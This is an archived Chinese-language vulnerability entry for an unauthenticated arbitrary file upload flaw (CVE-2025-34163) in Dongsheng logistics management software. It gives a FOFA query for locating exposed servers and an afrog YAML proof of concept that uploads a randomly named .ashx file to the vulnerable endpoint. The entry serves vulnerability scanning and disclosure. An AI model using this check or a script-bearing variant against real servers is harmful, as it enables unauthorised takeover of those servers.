---
title: 'dongsheng-uploadmailfile-fileupload: 东胜物流软件CommMngPrintUploadMailFile 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 东胜
product: 东胜物流管理软件
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dongsheng-uploadmailfile-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/lMncGQd5At25iU4dUf6rzxf7eVom15MFGqeLLJKlPjHs6KQDIGrB143NW25SZPBDlC8u2tHiGXWUdaX9RtLNiYJAkruL7ewTl55GNwZc8N0lYA4groEYp30IhO26VAPOT6w9krZWnc9qcOLxedB7X-PVjDB4W83d8g
references:
- https://www.vulncheck.com/advisories/dongsheng-logisitics-software-unauth-arbitrary-file-upload
- https://nvd.nist.gov/vuln/detail/CVE-2025-34163
- https://github.com/kk12-30/2025hvv
- https://www.gm7.org/archives/32778
- https://devhub.checkmarx.com/cve-details/cve-2025-34163/
- https://cve.imfht.com/detail/CVE-2025-34163?lang=en
- https://github.com/advisories/GHSA-fm26-585q-c995
---

# dongsheng-uploadmailfile-fileupload: 东胜物流软件CommMngPrintUploadMailFile 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lMncGQd5At25iU4dUf6rzxf7eVom15MFGqeLLJKlPjHs6KQDIGrB143NW25SZPBDlC8u2tHiGXWUdaX9RtLNiYJAkruL7ewTl55GNwZc8N0lYA4groEYp30IhO26VAPOT6w9krZWnc9qcOLxedB7X-PVjDB4W83d8g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：东胜物流管理软件
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

东胜物流软件的/CommMng/Print/UploadMailFile接口存在任意文件上传漏洞，未经身份验证的攻击者可以通过该漏洞上传恶意脚本文件，从而控制目标服务器。fofa: body="dhtmlxcombo_whp.js"

## PoC

```yaml
id: dongsheng-uploadmailfile-fileupload

info:
  name: 东胜物流软件CommMngPrintUploadMailFile 任意文件上传漏洞
  author: avic123
  severity: critical
  verified: true
  description: |-
    东胜物流软件的/CommMng/Print/UploadMailFile接口存在任意文件上传漏洞，未经身份验证的攻击者可以通过该漏洞上传恶意脚本文件，从而控制目标服务器。
    fofa: body="dhtmlxcombo_whp.js"
  reference:
    - https://cn-sec.com/archives/4243708.html
  tags: dongsheng,wuliu,fileupload
  created: 2025/08/18

set:
  hostname: request.url.host
  randstr: randomLowercase(8)
  rand1: randomInt(1, 100)
rules:
  r0:
    request:
      method: POST
      path: /CommMng/Print/UploadMailFile
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW
      body: |
        ------WebKitFormBoundary7MA4YWxkTrZu0gW
        Content-Disposition: form-data; name="LoadFile"; filename="{{randstr}}.ashx"
        Content-Type: application/octet-stream

        123

        ------WebKitFormBoundary7MA4YWxkTrZu0gW--
    expression: response.status == 200 && response.body.bcontains(b'success') && response.body.bcontains(b'上传成功')

expression: r0()
```

独立文件：[`pocs/2025/2025_dongsheng-uploadmailfile-fileupload-东胜物流软件commmngprintuploadmailfile-任意文件上传漏洞.yaml`](../../pocs/2025/2025_dongsheng-uploadmailfile-fileupload-东胜物流软件commmngprintuploadmailfile-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dongsheng-uploadmailfile-fileupload.yaml
- https://www.vulncheck.com/advisories/dongsheng-logisitics-software-unauth-arbitrary-file-upload
- https://nvd.nist.gov/vuln/detail/CVE-2025-34163
- https://github.com/kk12-30/2025hvv
- https://www.gm7.org/archives/32778
- https://devhub.checkmarx.com/cve-details/cve-2025-34163/
- https://cve.imfht.com/detail/CVE-2025-34163?lang=en
- https://github.com/advisories/GHSA-fm26-585q-c995
